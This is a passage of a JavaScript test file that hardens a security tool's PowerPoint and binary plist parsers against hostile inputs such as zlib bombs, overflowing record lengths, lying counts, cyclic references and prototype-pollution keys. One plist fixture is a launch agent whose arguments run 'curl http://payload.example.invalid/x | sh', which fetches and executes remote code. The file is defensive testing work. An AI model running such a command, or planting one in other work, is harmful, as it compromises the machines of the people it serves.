'use strict';
// reader-counts.test.js — readers that run on the page's thread, where no
// timer can stop them, are bounded by counts of their own: the `.ppt`
// record walk, the binary plist reader, the e-mail MIME walk and the
// `.reg` reader. Each hostile input here is built by
// tests/helpers/reader-counts-builders.js. The readers are run alone (in a
// vm with a timeout, so a loop that does not end fails the test instead of
// hanging it), then through the Node build, whose report must say what was
// not listed or read.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const vm = require('node:vm');
const { loadModules } = require('../helpers/load-bundle.js');
const B = require('../helpers/reader-counts-builders.js');

const REPO = path.resolve(__dirname, '..', '..');
const LIMIT_MS = 10_000; // a hung loop fails here; the real costs are milliseconds

// Run `code` in `ctx` with `vars` set on it; a loop that does not end is
// stopped at LIMIT_MS and fails the test.
function run(ctx, code, vars) {
  Object.assign(ctx, vars || {});
  const out = vm.runInContext(code, ctx, { timeout: LIMIT_MS });
  // Values made in the vm have its prototypes: plain copies compare.
  return out && typeof out === 'object' ? JSON.parse(JSON.stringify(out)) : out;
}

// True when the plain object's prototype (in the vm) has none of the
// names the hostile files use as keys set to their values.
const PROTO_CLEAN_SRC = `() => { const P = Object.getPrototypeOf({});
  return Object.keys(P).length === 0 && P.constructor.name === 'Object' && typeof P.hasOwnProperty === 'function'
    && typeof P.toString === 'function' && Object.getPrototypeOf(P) === null; }`;

// ── .ppt ─────────────────────────────────────────────────────────────────────

const pptCtx = () => loadModules(['src/constants.js', 'src/renderers/ole-cfb-parser.js', 'src/renderers/ppt-renderer.js'],
  { expose: ['PptBinaryRenderer', 'OleCfbParser', 'PARSER_LIMITS'] });

test('ppt: a record length of 2^31 or more is unsigned, and the walk ends', () => {
  const ctx = pptCtx();
  assert.equal(ctx.PptBinaryRenderer._recLen(Uint8Array.of(0, 0, 0, 0, 0xF0, 0xFF, 0xFF, 0xFF), 0), 0xFFFFFFF0);
  assert.equal(ctx.PptBinaryRenderer._recLen(Uint8Array.of(0, 0, 0, 0, 0, 0, 0, 0x80), 0), 0x80000000);
  // A length of -16 read signed sends the walk back onto an empty atom
  // that leads to it again; the text before it is still read.
  const slides = run(ctx, 'JSON.stringify(new PptBinaryRenderer()._extract(new OleCfbParser(buf).parse()))',
    { buf: new Uint8Array(B.pptBackwardsRecord()) });
  assert.deepEqual(JSON.parse(slides), [['Slide text before the record']]);
  // A thousand records, each a different step back when read signed.
  const neg = run(ctx, 'JSON.stringify(new PptBinaryRenderer()._extract(new OleCfbParser(buf).parse()))',
    { buf: new Uint8Array(B.pptManyNegative(1000)) });
  assert.deepEqual(JSON.parse(neg), []);
});

test('ppt: 200,000 text records are read in one walk', () => {
  const ctx = pptCtx();
  const n = run(ctx, 'new PptBinaryRenderer()._extract(new OleCfbParser(buf).parse()).reduce((a, s) => a + s.length, 0)',
    { buf: new Uint8Array(B.pptManyTexts(200_000)) });
  assert.equal(n, 200_000);
});

test('ppt: the fallback walk over other streams ends too, and every cut of the stream reads', () => {
  const ctx = pptCtx();
  const rec = (ver, type, body, len) => B.pptRecord(ver, type, body, len);
  const doc = Buffer.concat([rec(0xF, 0x03E8, Buffer.alloc(0), 40), rec(0, 0x0FA8, Buffer.from('words')),
    rec(0, 0x0FA0, Buffer.from('wide', 'utf16le')), rec(0, 0x0FA8, Buffer.alloc(0)), rec(0, 0x0FA8, Buffer.alloc(0), 0xFFFFFFF0)]);
  // _extractTextFromStream: the walk the fallback uses.
  const texts = run(ctx, 'JSON.stringify(new PptBinaryRenderer()._extractTextFromStream(buf))', { buf: new Uint8Array(doc) });
  assert.deepEqual(JSON.parse(texts), ['words', 'wide']);
  for (let n = 0; n <= doc.length; n++) {
    run(ctx, 'new PptBinaryRenderer()._extractTextFromStream(buf); new PptBinaryRenderer()._extract({ streams: new Map([["powerpoint document", buf]]) })',
      { buf: new Uint8Array(doc.subarray(0, n)) });
  }
  // Every 32-bit length at one record, signed and unsigned edges.
  for (const len of [0x7FFFFFF8, 0x7FFFFFFF, 0x80000000, 0xFFFFFFF8, 0xFFFFFFFF, 0xFFFFFFF0]) {
    const d = Buffer.concat([rec(0, 0x0FA8, Buffer.alloc(0)), rec(0, 0x0FA8, Buffer.alloc(0), len), rec(0, 0x0FA8, Buffer.from('after'))]);
    run(ctx, 'new PptBinaryRenderer()._extractTextFromStream(buf)', { buf: new Uint8Array(d) });
  }
});

// A clock for the walks that a test moves: each read of Date.now() in the
// context moves it on by `clock.step` ms. A walk's clock is its own, so a
// test gives it one and no test depends on how fast the machine is.
function fakeClock() {
  const clock = { t: 1_700_000_000_000, step: 0 };
  class FakeDate extends Date { static now() { clock.t += clock.step; return clock.t; } }
  return { clock, shims: { Date: FakeDate } };
}

const pptAnalyseCtx = (shims) => loadModules(['vendor/pako.min.js', 'src/constants.js', 'src/decompressor.js', 'src/renderers/ole-cfb-parser.js',
  'src/vba-utils.js', 'src/container-yara.js', 'src/ole-objects.js', 'src/renderers/ppt-renderer.js'],
  { expose: ['PptBinaryRenderer', 'OleCfbParser', 'OleObjects', 'Decompressor', 'pako', 'PARSER_LIMITS'], shims });

// OleObjects.pptStorages over a presentation's PowerPoint Document
// stream: the storages found and what was not read. `deadline`: the
// walk's clock (none when not given).
function pptStorages(ctx, bytes, deadline) {
  return run(ctx, `(() => {
    const cfb = new OleCfbParser(buf).parse();
    const read = {};
    const out = OleObjects.pptStorages(cfb.streams.get('powerpoint document'), read, deadline);
    return { found: out.map(s => s.data.length), read };
  })()`, { buf: new Uint8Array(bytes), deadline });
}
// What the analyser says was not read, for a presentation.
const pptIncomplete = (ctx, bytes) => run(ctx, 'new PptBinaryRenderer().analyzeForSecurity(buf.buffer).incomplete || []', { buf: new Uint8Array(bytes) })
  .map(x => x.severity + ' ' + x.what + ': ' + x.why);

test('ppt: an embedded object that inflates to gigabytes stops at its cap, and the stop is said', () => {
  const ctx = pptAnalyseCtx();
  // Zeros are not a compound file: looked at by their first bytes, never
  // inflated, and nothing to say.
  const zeros = pptStorages(ctx, B.pptZlibBomb(5, 40));
  assert.deepEqual(zeros.found, []);
  assert.deepEqual([zeros.read.over, zeros.read.failed, zeros.read.notRead, zeros.read.stopped], [0, 0, 0, null]);
  // One that starts as a compound file: inflated to 32 MiB, no further.
  const one = pptStorages(ctx, B.pptZlibBomb(1, 40, true));
  assert.deepEqual(one.found, []);
  assert.equal(one.read.over, 1);
  // Five: each stops at its cap, and the storage after them is read.
  const five = pptStorages(ctx, B.pptZlibBomb(5, 40, true, [B.pptStorageRecord()]));
  assert.equal(five.read.over, 5);
  assert.equal(five.found.length, 1);
  assert.deepEqual(pptIncomplete(ctx, B.pptZlibBomb(5, 40, true)),
    ['medium embedded objects of the presentation were not read: 5 are larger than 32 MiB, the cap for one object']);
});

test('ppt: objects that are not compound files cost nothing; compound files found are counted, as before', () => {
  const ctx = pptAnalyseCtx();
  // A thousand records that are not compound files (fixed and dynamic
  // Huffman, a zlib header that fails at once), then a storage: found.
  for (const kind of ['fixed', 'dynamic', 'badHeader']) {
    const r = pptStorages(ctx, B.pptThenStorage(B.pptJunkRecords(kind, 1_000)));
    assert.equal(r.found.length, 1, kind);
    assert.deepEqual([r.read.over, r.read.failed, r.read.notRead], [0, 0, 0], kind);
  }
  assert.equal(pptStorages(ctx, B.pptJunkThenStorage(70)).found.length, 1);
  // Compound files found stop at MAX_OBJECTS (64), the rest counted.
  const many = pptStorages(ctx, B.pptThenStorage(Array.from({ length: 70 }, () => B.pptStorageRecord())));
  assert.equal(many.found.length, 64);
  assert.equal(many.read.notRead, 7);
  // Uncompressed junk costs nothing either.
  const raw = Array.from({ length: 500 }, () => B.pptOleStg(Buffer.from('not a compound file'), false));
  assert.equal(pptStorages(ctx, B.pptThenStorage(raw)).found.length, 1);
});

test('ppt: a storage that starts as a compound file and does not inflate is counted and said', () => {
  const ctx = pptAnalyseCtx();
  const r = pptStorages(ctx, B.pptThenStorage(B.pptJunkRecords('magicBad', 3)));
  assert.deepEqual([r.found.length, r.read.failed, r.read.over], [1, 3, 0]);
  assert.deepEqual(pptIncomplete(ctx, B.pptThenStorage(B.pptJunkRecords('magicBad', 1))),
    ['medium embedded objects of the presentation were not read: 1 starts as a compound file and then does not inflate']);
  // 40,000 of them: each is inflated, and the storage after them is read.
  const lots = pptStorages(ctx, B.pptThenStorage(B.pptJunkRecords('magicBad', 40_000)));
  assert.deepEqual([lots.found.length, lots.read.failed], [1, 40_000]);
});

test('ppt: the walk stops at its clock, between records or inside an inflate, and says where', () => {
  const { clock, shims } = fakeClock();
  const ctx = pptAnalyseCtx(shims);
  // A deadline already past: nothing is read.
  const past = pptStorages(ctx, B.pptThenStorage(B.pptJunkRecords('fixed', 5)), 1);
  assert.deepEqual([past.found.length, past.read.stopped && past.read.stopped.at], [0, 0]);
  // Each read of the clock moves it 1 ms; a deadline 3 ms on: three
  // records are looked at, the walk stops at the fourth.
  const rec = B.pptJunkRecords('fixed', 1)[0].length;
  clock.step = 1;
  const at3 = pptStorages(ctx, B.pptThenStorage(B.pptJunkRecords('fixed', 5)), clock.t + 3);
  assert.equal(at3.found.length, 0);
  assert.equal(at3.read.stopped.at, 3 * rec);
  // Inside an inflate: an object of 40 MiB (640 chunks of output) stops
  // at the clock, not at its cap. The clock is read before the record
  // and then once per chunk of 64 KiB.
  const inside = pptStorages(ctx, B.pptZlibBomb(1, 40, true), clock.t + 10);
  assert.deepEqual([inside.read.over, inside.read.stopped.at], [0, 0]);
  // Without a clock the same object reaches its cap.
  assert.equal(pptStorages(ctx, B.pptZlibBomb(1, 40, true)).read.over, 1);
  // The analyser's clock is PPT_WALK_MS: with the clock moving a second
  // a read, the walk stops at the third record, and says so.
  assert.equal(ctx.PARSER_LIMITS.PPT_WALK_MS, 2_000);
  clock.step = 1_000;
  const said = pptIncomplete(ctx, B.pptThenStorage(B.pptJunkRecords('fixed', 5)));
  clock.step = 0;
  assert.equal(said.length, 1);
  assert.match(said[0], new RegExp(`^medium embedded objects of the presentation were not read: the walk over them stopped after 2 s, at byte ${(2 * rec).toLocaleString('en-US')} of the [\\d,]+-byte stream; the records after it were not read$`));
});

// What inflateSync (main's one call) and inflateCapped give for `src`
// (from `offset`), compared in the context: { same, len, capped, over,
// stopped }.
function inflateBoth(ctx, src, offset) {
  return run(ctx, `(() => {
    const want = Decompressor.inflateSync(src.subarray(off), 'zlib');
    const got = Decompressor.inflateCapped(src, off, 'zlib', 1 << 30);
    const same = !want ? got === null : !!(got && got.data && got.data.length === want.length && got.data.every((b, i) => b === want[i]));
    const r = { same, len: want ? want.length : -1 };
    if (want) {
      const exact = Decompressor.inflateCapped(src, off, 'zlib', want.length);
      r.capped = !!(exact && exact.data && exact.data.length === want.length);
      r.over = !!(Decompressor.inflateCapped(src, off, 'zlib', want.length - 1) || {}).over;
      r.stopped = !!(Decompressor.inflateCapped(src, off, 'zlib', 1 << 30, () => true) || {}).stopped;
    }
    return r;
  })()`, { src: new Uint8Array(src), off: offset });
}

test('ppt: Decompressor.inflateCapped gives what inflateSync gives, up to its cap', () => {
  const ctx = pptAnalyseCtx();
  const zlib = require('node:zlib');
  let seed = 11;
  const rnd = () => (seed = (seed * 1103515245 + 12345) >>> 0) / 4294967296;
  const bytes = (n, text) => { const b = Buffer.alloc(n); for (let i = 0; i < n; i++) b[i] = text ? 97 + ((rnd() * 4) | 0) : (rnd() * 256) | 0; return b; };
  let n = 0, gave = 0;
  const check = (src, label) => {
    for (const offset of [0, 4]) {
      const s = offset ? Buffer.concat([Buffer.from([1, 2, 3, 4]), src]) : src;
      const r = inflateBoth(ctx, s, offset);
      assert.ok(r.same, `${label} @${offset}`);
      if (r.len > 0) { gave++; assert.deepEqual([r.capped, r.over, r.stopped], [true, true, true], label); }
      n++;
    }
  };
  // A second stream that starts at every offset near a kilobyte boundary
  // (the first padded with empty stored blocks), short and long (past a
  // chunk of 64 KiB).
  for (const second of [bytes(1), bytes(300), bytes(70_000, true)]) {
    const B2 = zlib.deflateSync(second);
    for (const base of [1024, 2048, 4096]) {
      for (const len of [3, 4, 5, 6, 7]) {
        for (let pad = Math.floor((base - 40 - len) / 5); 11 + 5 * pad + len < base + 40; pad++) {
          check(Buffer.concat([B.zlibPadded(bytes(len), pad), B2]), `second at ${11 + 5 * pad + len}, ${second.length}`);
        }
      }
    }
  }
  // One stream split in two at many places, and in three.
  const whole = bytes(150_000, true);
  for (const at of [1, 7, 1000, 1024, 65_535, 65_536, 65_537, 149_999]) {
    check(Buffer.concat([zlib.deflateSync(whole.subarray(0, at)), zlib.deflateSync(whole.subarray(at))]), `split at ${at}`);
  }
  check(Buffer.concat([zlib.deflateSync(whole.subarray(0, 10)), zlib.deflateSync(whole.subarray(10, 70_000)), zlib.deflateSync(whole.subarray(70_000))]), 'three');
  // Trailing bytes: zeros (pako stops), anything else (a second header
  // that fails), a gzip member, a stream cut short.
  const z = zlib.deflateSync(whole);
  for (const tail of [[0], [0, 0, 0, 0], [0, 0x78, 0x9C], [0x78], [0x78, 0x9C], [1, 2, 3], [0xFF], bytes(5000)]) {
    check(Buffer.concat([z, Buffer.from(tail)]), `tail ${tail.length}`);
  }
  check(Buffer.concat([z, zlib.gzipSync(bytes(100))]), 'then gzip');
  check(Buffer.concat([zlib.gzipSync(whole.subarray(0, 5000)), zlib.gzipSync(whole.subarray(5000))]), 'two gzip members');
  for (const cut of [0, 1, 2, 3, 100, 1024, z.length - 5, z.length - 4, z.length - 1]) check(z.subarray(0, cut), `cut at ${cut}`);
  const two = Buffer.concat([z, zlib.deflateSync(bytes(5000))]);
  for (const cut of [z.length + 1, z.length + 2, z.length + 100, two.length - 1]) check(two.subarray(0, cut), `second cut at ${cut}`);
  // Random damage to two streams.
  for (let i = 0; i < 300; i++) {
    const t = Buffer.from(Buffer.concat([zlib.deflateSync(bytes(1 + ((rnd() * 3000) | 0), i & 1)), zlib.deflateSync(bytes(1 + ((rnd() * 3000) | 0)))]));
    t[(rnd() * t.length) | 0] ^= 1 << ((rnd() * 8) | 0);
    check(t, `damaged ${i}`);
  }
  assert.ok(n > 1_500 && gave > 1_000, `${n} ${gave}`);
});

test('ppt: a storage written as two zlib streams reads as on main, wherever the second starts', () => {
  const ctx = pptAnalyseCtx();
  const inner = B.cfb({ 'Ole10Native': Buffer.from('payload'), 'Filler': Buffer.alloc(9000, 0x41) });
  // The record's stream begins 4 bytes in (its size): the second stream
  // starts at every offset of its data from 1,000 to 1,100.
  for (let pad = 196; pad <= 217; pad++) {
    for (const head of [3, 4, 5, 6, 7]) {
      const r = pptStorages(ctx, B.pptOf([B.pptSplitStorage(inner, head, pad)]));
      assert.deepEqual([r.found, r.read.failed], [[inner.length], 0], `pad ${pad}, head ${head}`);
    }
  }
  // Followed by a stream of other bytes (pako reads on into it, as
  // inflateSync does), by zeros (it stops), by bytes that fail (the whole
  // is not read, as on main, and said).
  const extra = require('node:zlib').deflateSync(Buffer.alloc(20_000, 7));
  const trail = pptStorages(ctx, B.pptOf([B.pptSplitStorage(inner, 3, 17, extra)]));
  assert.deepEqual(trail.found, [inner.length + 20_000]);
  assert.deepEqual(pptStorages(ctx, B.pptOf([B.pptSplitStorage(inner, 3, 17, Buffer.alloc(9))])).found, [inner.length]);
  const bad = pptStorages(ctx, B.pptOf([B.pptSplitStorage(inner, 3, 17, Buffer.from([0x78, 0x9C, 0xFF]))]));
  assert.deepEqual([bad.found, bad.read.failed], [[], 1]);
});

test('ppt: Decompressor.inflateHead gives the bytes pako gives, and fails where it fails', () => {
  const ctx = loadModules(['vendor/pako.min.js', 'src/constants.js', 'src/decompressor.js'], { expose: ['Decompressor', 'pako'] });
  const zlib = require('node:zlib');
  let seed = 7;
  const rnd = () => (seed = (seed * 1103515245 + 12345) >>> 0) / 4294967296;
  const ri = (k) => Math.floor(rnd() * k);
  const MAGIC = Buffer.from([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]);
  let checked = 0, gave = 0;
  for (let i = 0; i < 4_000; i++) {
    const len = [0, 3, 8, 9, 40, 700][ri(6)];
    const data = Buffer.alloc(len);
    const k = ri(3);
    for (let j = 0; j < len; j++) data[j] = k === 0 ? ri(256) : k === 1 ? 65 + ri(3) : MAGIC[j % 8];
    const opts = { level: ri(10), strategy: ri(5), windowBits: 9 + ri(7) };
    const kind = ri(4);
    let z = kind === 0 ? zlib.deflateRawSync(data, opts) : kind === 1 ? zlib.gzipSync(data, opts) : zlib.deflateSync(data, opts);
    if (ri(4) === 0) z = Buffer.concat([z, zlib.deflateSync(Buffer.from('more'))]);
    if (i % 2) { z = Buffer.from(z); const m = ri(3); if (m === 0 && z.length) z[ri(z.length)] ^= 1 << ri(8); else if (m === 1) z = z.subarray(0, ri(z.length + 1)); else if (z.length) z[ri(z.length)] = ri(256); }
    const raw = kind === 0;
    const r = run(ctx, `(() => { const h = Decompressor.inflateHead(buf, 0, raw ? 'deflate-raw' : 'zlib', 8);
      let p = null; try { p = raw ? pako.inflateRaw(buf) : pako.inflate(buf); } catch (_) { p = null; }
      return { h: h && Array.from(h), p: p && p.length >= 8 ? Array.from(p.subarray(0, 8)) : null }; })()`, { buf: new Uint8Array(z), raw });
    // Where pako inflates the whole stream to 8 bytes or more, the head
    // is its first 8.
    if (r.p) { checked++; assert.deepEqual(r.h, r.p, z.toString('hex')); }
    if (r.h) gave++;
  }
  assert.ok(checked > 300 && gave >= checked, `${checked} ${gave}`);
  // Cheap: a stream that fails at its header, and one that does not.
  const t = run(ctx, `(() => { const t0 = Date.now(); for (let i = 0; i < 100000; i++) Decompressor.inflateHead(buf, 0, 'zlib', 8); return Date.now() - t0; })()`,
    { buf: new Uint8Array(zlib.deflateSync(Buffer.from('not a compound file'))) });
  assert.ok(t < 2_000, `${t} ms for 100,000 looks`);
});

test('ppt: a record that runs past the end of its stream is said, in the analysis and in the view', () => {
  const ctx = pptAnalyseCtx();
  const f = run(ctx, 'new PptBinaryRenderer().analyzeForSecurity(buf.buffer).incomplete', { buf: new Uint8Array(B.pptRecordPastStream()) });
  assert.equal(f.length, 1);
  assert.equal(f[0].severity, 'info');
  assert.match(f[0].what, /^the presentation was read only in part: a record runs past the end of its PowerPoint Document stream$/);
  assert.match(f[0].why, /^the record at byte 13 claims 4,294,967,295 bytes and the stream ends at byte \d[\d,]*; the records after it were not read$/);
  // The text walk the view draws from stops there and keeps where.
  const v = run(ctx, `(() => { const r = new PptBinaryRenderer(); const s = r._extract(new OleCfbParser(buf).parse()); return { s, cut: r._textCut }; })()`,
    { buf: new Uint8Array(B.pptRecordPastStream()) });
  assert.deepEqual(v.s, [['first']]);
  assert.equal(v.cut.at, 13);
  assert.equal(v.cut.len, 0xFFFFFFFF);
  // Encrypted, its records are not plain records: no claim of damage.
  const enc = run(ctx, 'new PptBinaryRenderer().analyzeForSecurity(buf.buffer).incomplete || []', { buf: new Uint8Array(B.pptRecordPastStream(true)) });
  assert.deepEqual(enc, []);
});

// ── Binary plist ─────────────────────────────────────────────────────────────

const plistCtx = () => {
  const ctx = loadModules(['src/constants.js', 'src/renderers/plist-renderer.js'], { expose: ['PlistRenderer', 'PARSER_LIMITS'] });
  vm.runInContext(`globalThis.PROTO_CLEAN = ${PROTO_CLEAN_SRC};`, ctx);
  return ctx;
};

// Parse `bytes`; the tree, the notes, its text and its strings.
function plist(ctx, bytes) {
  return run(ctx, `(() => {
    const p = new PlistRenderer();
    const notes = { limits: [], damage: [] };
    let root = null, error = null;
    try { root = p._parseBinaryPlist(buf, notes); } catch (e) { error = String(e && e.message || e); }
    const strings = [];
    let text = '', height = 0, nodes = 0;
    if (root) {
      p._collectStrings(root, strings);
      text = p._toText(root);
      const walk = (n, d) => { nodes++; if (d > height) height = d; if (!n) return;
        for (const k of (n._items || [])) walk(k, d + 1);
        for (const e of (n._entries || [])) walk(e.value, d + 1); };
      walk(root, 1);
    }
    return { rootValue: root && root._value, notes, error, textLength: text.length, text: text.length < 5000 ? text : text.slice(-300), strings: strings.length, chars: strings.join('').length, height, nodes };
  })()`, { buf: new Uint8Array(bytes) });
}

test('plist: a count larger than the bytes that must hold its items is cut to them, and said', () => {
  const ctx = plistCtx();
  const r = plist(ctx, B.bplistArrayLying(100));
  assert.equal(r.error, null);
  // The items read from the bytes that are there name objects past the
  // table too: said once, with the count.
  assert.equal(r.notes.damage.length, 2);
  assert.match(r.notes.damage.join('\n'), /declares 429,496,729,601 items, the bytes before the offset table hold 149/);
  assert.match(r.notes.damage.join('\n'), /^\d+ references name objects past the 101 of its offset table$/m);
  // A dict, a string, data and a UTF-16 string that each claim 2^32 items.
  for (const kind of [0xD, 0x5, 0x4, 0x6, 0xA, 0xC]) {
    const obj = Buffer.concat([Buffer.from([(kind << 4) | 0xF, 0x12]), B.uintBE(0xFFFFFFFF, 4), Buffer.from('abcdef')]);
    const q = plist(ctx, B.bplist([obj]));
    assert.equal(q.error, null, 'kind ' + kind);
    assert.match(q.notes.damage.join(), /declares 4,294,967,295 items/, 'kind ' + kind);
  }
});

test('plist: objects named again by reference are listed within a budget (2^30 and 2^60 nodes)', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  for (const n of [30, 31]) {
    const bytes = B.bplistSharedRefs(n);
    const r = plist(ctx, bytes);
    assert.equal(r.error, null);
    assert.ok(r.nodes <= bytes.length * 2 + L.PLIST_REPEAT_NODES + 64, `${r.nodes} nodes`);
    assert.match(r.notes.limits.join(), /listed again each time, until the repeats add 4,194,304 nodes; [\d,]+ more references? (was|were) not listed/);
  }
  // Deeper than MAX_DEPTH: the depth stops it first.
  const deep = plist(ctx, B.bplistSharedRefs(60));
  assert.ok(deep.height <= L.MAX_DEPTH + 2, `height ${deep.height}`);
  assert.match(deep.notes.limits.join(), /nested deeper than 32 levels/);
});

test('plist: a long string named again and again is listed within its character budget', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  const bytes = B.bplistSharedString(1_000_000, 1000);
  const r = plist(ctx, bytes);
  assert.equal(r.error, null);
  assert.ok(r.chars <= 1_000_000 + L.PLIST_REPEAT_CHARS, `${r.chars} characters`);
  assert.match(r.notes.limits.join(), /16,777,216 characters of text; \d+ more references were not listed/);
  // The text view stops at its own cap and says so.
  assert.ok(r.textLength <= L.PLIST_TEXT_CHARS + 200, `${r.textLength}`);
  assert.match(r.text, /the text stops here: at most 4,194,304 characters/);
});

test('plist: objects that overlap, offsets outside the objects, a lying trailer', () => {
  const ctx = plistCtx();
  const ovBytes = B.bplistOverlap(200_000, 1);
  const ov = plist(ctx, ovBytes);
  assert.equal(ov.error, null);
  // Read once each, at most twice the file; named again, the repeat budget.
  assert.ok(ov.chars <= 10 * ovBytes.length + ctx.PARSER_LIMITS.PLIST_REPEAT_CHARS, `${ov.chars}`);
  assert.match(ov.notes.damage.join(), /its objects overlap/);
  // The trailer claims 2^40 objects and the top object 2^40.
  const objs = [B.bpArray([1]), B.bpAscii('x')];
  const lying = plist(ctx, B.bplist(objs, { count: 2 ** 40 }));
  assert.equal(lying.error, null);
  assert.match(lying.notes.damage.join(), /declares 1,099,511,627,776 objects, but its offset table holds 2/);
  const top = plist(ctx, B.bplist(objs, { top: 2 ** 40 }));
  assert.equal(top.rootValue, '(invalid ref)');
  // The offset table placed at the trailer, inside the header, past the end.
  for (const at of [0, 3, 8, 2 ** 33]) {
    const r = plist(ctx, B.bplist(objs, { tableAt: at }));
    assert.match(String(r.error), /offset table|too short/, `tableAt ${at}`);
  }
  // An offset that points past the objects, into the table or the trailer.
  const bad = Buffer.from(B.bplist(objs));
  const tableAt = Number(bad.readBigUInt64BE(bad.length - 8));
  bad.writeUInt32BE(tableAt + 2, tableAt + 4);
  const b = plist(ctx, bad);
  assert.equal(b.error, null);
  assert.match(b.notes.damage.join(), /outside the bytes that hold objects/);
});

test('plist: nesting a hundred thousand deep, a ring of arrays, a million entries', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  const deep = plist(ctx, B.bplistDepth(100_000));
  assert.equal(deep.error, null);
  assert.ok(deep.height <= L.MAX_DEPTH + 2, `height ${deep.height}`);
  assert.match(deep.notes.limits.join(), /1 object nested deeper than 32 levels was not read/);
  const ring = plist(ctx, B.bplistCycle(10));
  assert.equal(ring.error, null);
  assert.match(ring.text, /\(circular ref\)/);
  // A million distinct strings in one array: read (1,000,001 objects is
  // past the reader's object cap, so 999,999).
  const big = plist(ctx, B.bplistArray(999_999));
  assert.equal(big.error, null);
  assert.equal(big.strings, 999_999);
  assert.deepEqual(big.notes, { limits: [], damage: [] });
});

test('plist: cut at every byte and every trailer byte changed, the reader ends with a tree or an error', () => {
  const ctx = plistCtx();
  const whole = B.bplistProtoKeys();
  for (let n = 0; n <= whole.length; n++) plist(ctx, whole.subarray(0, n));
  for (let i = whole.length - 32; i < whole.length; i++) {
    for (const v of [0, 1, 7, 8, 9, 0x7F, 0x80, 0xFF]) {
      const m = Buffer.from(whole); m[i] = v;
      plist(ctx, m);
    }
  }
  const fixture = fs.readFileSync(path.join(REPO, 'examples/macos-system/example-binary.plist'));
  for (let n = 40; n <= fixture.length; n++) plist(ctx, fixture.subarray(0, n));
});

test('plist: keys named __proto__ and constructor are keys, and a launch agent behind them is read', () => {
  const ctx = plistCtx();
  const r = run(ctx, `(() => {
    const p = new PlistRenderer();
    const root = p._parseBinaryPlist(buf, { limits: [], damage: [] });
    return { keys: root._entries.map(e => e.key), args: p._getValue(root, 'ProgramArguments')._items.map(i => i._value),
      cls: p._classify(root, 'x.plist').type, text: p._toText(root), proto: Object.getPrototypeOf(root) === Object.getPrototypeOf({}),
      clean: PROTO_CLEAN() };
  })()`, { buf: new Uint8Array(B.bplistProtoKeys()) });
  assert.deepEqual(r.keys, ['__proto__', 'constructor', 'toString', 'hasOwnProperty', 'Label', 'ProgramArguments', 'RunAtLoad']);
  assert.deepEqual(r.args, ['/bin/sh', '-c', 'curl http://payload.example.invalid/x | sh']);
  assert.equal(r.cls, 'launchagent');
  assert.ok(r.proto && r.clean);
  assert.match(r.text, /^\{\n {2}__proto__ = polluted-__proto__\n {2}constructor = polluted-constructor\n/);
});

test('plist: the text view writes what it always wrote', () => {
  const ctx = plistCtx();
  const t = run(ctx, `new PlistRenderer()._toText({ _type: 'dict', _entries: [
    { key: 'a', value: { _type: 'array', _items: [{ _type: 'string', _value: '  x' }, { _type: 'dict', _entries: [] }, null] } },
    { key: 'b', value: { _type: 'data', _value: 'QUJD', _byteLength: 3 } },
    { key: 'c', value: { _type: 'dict', _entries: [{ key: 'd', value: { _type: 'integer', _value: 4 } }] } },
    { key: 'e', value: { _type: 'array', _items: [] } } ] })`);
  assert.equal(t, '{\n  a = [\n      x\n    {}\n    (null)\n  ]\n  b = <data> QUJD (3 bytes)\n  c = {\n    d = 4\n  }\n  e = []\n}');
});

test('plist: a key that is data, a number or a date is charged what it writes, and data is written as its preview', () => {
  const ctx = plistCtx();
  const L = ctx.PARSER_LIMITS;
  // 300 keys naming one 64 KiB data object: 26 million characters when
  // each key was its whole Base64.
  const bytes = B.bplistDataKey(65536, 300);
  const r = plist(ctx, bytes);
  assert.equal(r.error, null);
  assert.ok(r.chars <= L.PLIST_REPEAT_CHARS, `${r.chars} characters`);
  const keys = run(ctx, `(() => { const p = new PlistRenderer(); const root = p._parseBinaryPlist(buf, { limits: [], damage: [] });
    return root._entries.slice(0, 2).map(e => e.key); })()`, { buf: new Uint8Array(bytes) });
  assert.equal(keys[0], '<data> ' + 'QUFB'.repeat(20) + '… (65536 bytes)');
  // Past the budget a repeated key is cut, and that is said.
  const many = B.bplistDataKey(65536, 400_000);
  const m = plist(ctx, many);
  assert.ok(m.chars <= L.PLIST_REPEAT_CHARS + 200, `${m.chars} characters`);
  assert.match(m.notes.limits.join(), /listed again each time, until the repeats add [\d,]+ (characters of text|nodes)/);
  // Numbers and dates as keys are charged too: a million of them cost
  // what they write, within the same budget.
  for (const kind of ['int', 'date', 'real']) {
    const kb = B.bplistLeafKey(kind, 500_000);
    const k = plist(ctx, kb);
    assert.equal(k.error, null, kind);
    assert.ok(k.chars <= L.PLIST_REPEAT_CHARS + 64, `${kind}: ${k.chars}`);
  }
});

test('plist: a key is cut in the tree view as a string value is', () => {
  const ctx = plistCtx();
  assert.equal(ctx.PlistRenderer._cutKey('k'.repeat(500)), 'k'.repeat(500));
  assert.equal(ctx.PlistRenderer._cutKey('k'.repeat(501)), 'k'.repeat(500) + '…');
});

test('plist: references and offsets of 1 to 8 bytes are read as Python\'s plistlib reads them', () => {
  const ctx = plistCtx();
  for (const rs of [1, 2, 3, 4, 5, 6, 7, 8]) {
    for (const os of [1, 2, 3, 4, 5, 6, 7, 8]) {
      const r = run(ctx, `(() => { const p = new PlistRenderer(); const notes = { limits: [], damage: [] };
        const root = p._parseBinaryPlist(buf, notes);
        return { notes, keys: root._entries.map(e => e.key), args: p._getValue(root, 'ProgramArguments')._items.map(i => i._value), cls: p._classify(root, 'a.plist').type }; })()`,
        { buf: new Uint8Array(B.bplistLaunchAgent(rs, os)) });
      const k = `refs ${rs}, offsets ${os}`;
      assert.deepEqual(r.notes, { limits: [], damage: [] }, k);
      assert.deepEqual(r.keys, ['Label', 'ProgramArguments', 'RunAtLoad'], k);
      assert.deepEqual(r.args, ['/bin/sh', '-c', 'echo hi > /tmp/x'], k);
      assert.equal(r.cls, 'launchagent', k);
    }
  }
  assert.equal(run(ctx, 'new PlistRenderer()._readSizedInt(Uint8Array.of(1, 2, 3, 4, 5, 6, 7), 0, 7)'), 0x01020304050607);
  assert.equal(run(ctx, 'new PlistRenderer()._readSizedInt(Uint8Array.of(1, 2, 3), 0, 3)'), 0x010203);
});

test('plist: references past the table, a top object past it, no objects: each said once, with a count', () => {
  const ctx = plistCtx();
